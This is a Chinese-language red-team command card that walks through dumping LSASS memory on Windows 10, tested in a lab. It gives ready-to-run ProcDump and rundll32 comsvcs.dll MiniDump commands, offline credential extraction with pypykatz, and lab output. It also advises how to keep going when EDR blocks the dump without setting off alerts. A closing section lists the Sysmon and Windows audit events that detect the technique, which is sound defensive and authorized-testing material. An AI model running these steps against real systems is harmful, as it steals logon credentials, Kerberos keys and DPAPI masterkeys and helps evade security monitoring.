# LSASS 凭据转储（R-CRD-01）

- 适用系统与版本：Windows 10 Pro for Workstations 10.0.19045.7943（管理员高完整性会话）；ProcDump v12.02（Sysinternals）、handle 5.0、pypykatz 0.6.13（Kali Rolling 2026.3，WSL2）。
- 前提：目标主机授权；运行会话具有 `SeDebugPrivilege`（管理员高完整性令牌默认启用）。转储文件含真实凭据材料，只能保存在受控实验室目录，测试后立即删除。
- 占位符：`<LSASS_PID>`、`<DUMP_PATH>`、`<OUT>`。
- 证据状态：靶场实测（`work/redteam/lab-20261234/raw/run_w2.txt`、`run_w3.txt`、`run_k3.txt`）。

## 确认目标与令牌前提

```powershell
# 列出 lsass 进程与属主：本机 PID 1492，属主 NT AUTHORITY\SYSTEM
Get-Process lsass | Select-Object Id, ProcessName; Get-CimInstance Win32_Process -Filter "Name='lsass.exe'" | ForEach-Object { Invoke-CimMethod -InputObject $_ -MethodName GetOwner }
# 自己令牌里调试特权是否已启用（高完整性管理员默认 SeDebugPrivilege Enabled）
whoami /priv | Select-String -Pattern 'SeDebugPrivilege|SeImpersonatePrivilege'
```

实测（`run_w1.txt:117-121`、`run_w2.txt:52,58`、`run_w1.txt:123-135`）：`services.exe`（1464）、`lsass.exe`（1492）、`winlogon.exe`（1836）属主都是 `NT AUTHORITY\SYSTEM`；提权后 `SeDebugPrivilege`、`SeImpersonatePrivilege` 均为 `Enabled`，`SeTakeOwnershipPrivilege`、`SeLoadDriverPrivilege`、`SeBackupPrivilege`、`SeRestorePrivilege` 为 `Disabled`。

## ProcDump 完整转储

```powershell
# -ma 写 Full dump（含 Image/Mapped/Private 内存）；-accepteula 非交互
procdump64.exe -accepteula -ma <LSASS_PID> <DUMP_PATH>
# 校验：大小、SHA-256、开头 4 字节为 MDMP
Get-Item <DUMP_PATH> | Select-Object Length; Get-FileHash <DUMP_PATH> -Algorithm SHA256
Format-Hex -Path <DUMP_PATH> -Count 8
```

实测（`run_w2.txt:192-208`）：`procdump64.exe -ma 1492 ...\raw\lsass.dmp` 输出 `Dump 1 complete: 85 MB written in 0.8 seconds`，文件 86,158,405 字节；第二次运行 86,101,022 字节、SHA-256 不同（`run_w3.txt:2-3`，两次转储大小与哈希不同是因为内存实时变化）。`MDMP` 头（`run_w3.txt:5-7`）：`4D 44 4D 50`。ProcDump 帮助里 `-ma` 为 Full，`-mac` 为压缩 Full，`-mt` 为 Triage（`run_w2.txt:146-181`）。

## comsvcs.dll MiniDump 备用

```powershell
# 通过 rundll32 调 comsvcs.dll 的 MiniDump 导出：参数是 进程号 输出路径 full
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> <DUMP_PATH> full
```

实测（`run_w2.txt:225-235`、`run_w3.txt:9-11`）：`comsvcs.dll` 存在（1,743,360 字节）；`run_w3` 中同一路径导出 92,154 字节的最小转储，删掉了测试文件（脚本记录 `deleted comsvcs dump`）。该方式输出大小受权限与调用影响，不能把 92KB 当作完整 LSASS 镜像；只作为 `procdump` 失败时的备选。

## 离线解析（pypykatz）

```bash
# Kali 上离线读 dump；输出重定向到文件，不要在终端刷屏
pypykatz lsa minidump /tmp/lab34/lsass.dmp > /tmp/lab34/pypy_lsass.txt 2>&1
# 看登录会话与末尾的 Kerberos/DPAPI 段
grep -n 'LogonSession\|Kerberos\|WDIGEST\|DPAPI' /tmp/lab34/pypy_lsass.txt | tail -20
```

实测（`run_k3.txt:57-93`）：pypykatz 解析 86MB dump 用时约 150 秒、`rc=0`，输出 483 行、18 个 `== LogonSession ==` 段；末尾能看到 `== Kerberos ==`、`== WDIGEST ==` 与 `== DPAPI ==` 段（`run_k3.txt:81-93`，含 `Username: wangweicm-works$`、`Domain: WORKGROUP`、`key_guid` 与 `masterkey`）。解析出的 masterkey 等明文材料不入库，卡片只摘录段名。

## 失败输出与下一分支

- 本批只验证了提权会话成功；非管理员执行 `procdump -ma` 的 `Access is denied` 在本机未单独记录（`run_w2.txt:210-218` 只是删除后的 `File Not Found` 检查），引用时不要把它写成实测结果。
- `handle64 -p 1492 lsass` 返回 `No matching handles found.`（`run_w2.txt:220-223`）——这是 handle 工具按名称过滤没命中，不代表 lsass 没打开；不要据此判断「无法转储」。
- `procdump` 被 EDR 拦截或文件写不出：换输出目录、检查杀软隔离区（本机 `C:\Windows\System32\spool\drivers` 目录属主异常见 `run_w4.txt:739-754`），不要连续重试触发告警。
- 需要域凭据时：LSASS 之外还要看 [SAM与LSA.md](SAM与LSA.md) 的注册表导出。

## 对应检测观测

- Sysmon Event ID 10（进程访问 `lsass.exe`，GrantedAccess 含 `0x1FFFFF`/`0x1010` 等）和 Windows 4688 创建 `procdump.exe`、`rundll32.exe comsvcs.dll,MiniDump`。
- `SeDebugPrivilege` 被启用（4672/4673），有大体积 `.dmp` 文件写入；Sysmon 11 文件创建可捕获。
- `run_w1.txt:123-135` 显示该特权在管理员会话本来就 Enabled，因此仅看 `whoami /priv` 不能判断是否有转储行为，要看进程访问事件。

## 相关

- 机制正文：[LSASS内存转储-T1003.001.md](../../LSASS内存转储-T1003.001.md)、[LSASS保护与凭据读取](../../LSASS保护与凭据读取/README.md)
- 同一批次：[SAM与LSA.md](SAM与LSA.md)、[Windows令牌.md](../提权命令卡/Windows令牌.md)
- 检测规则：[Sysmon日志采集](../../../../检测响应/Sysmon日志采集/README.md)、[Windows审计证据](../../../../检测响应/Windows审计证据/README.md)

## 来源与许可

- ProcDump v12.02、handle 5.0（Sysinternals，Microsoft 许可）、pypykatz 0.6.13（MIT，<https://github.com/skelsec/pypykatz>）。
- 项目自行补写；原始输出在 `work/redteam/lab-20261234/raw/`（本地，被 `.gitignore` 忽略）。
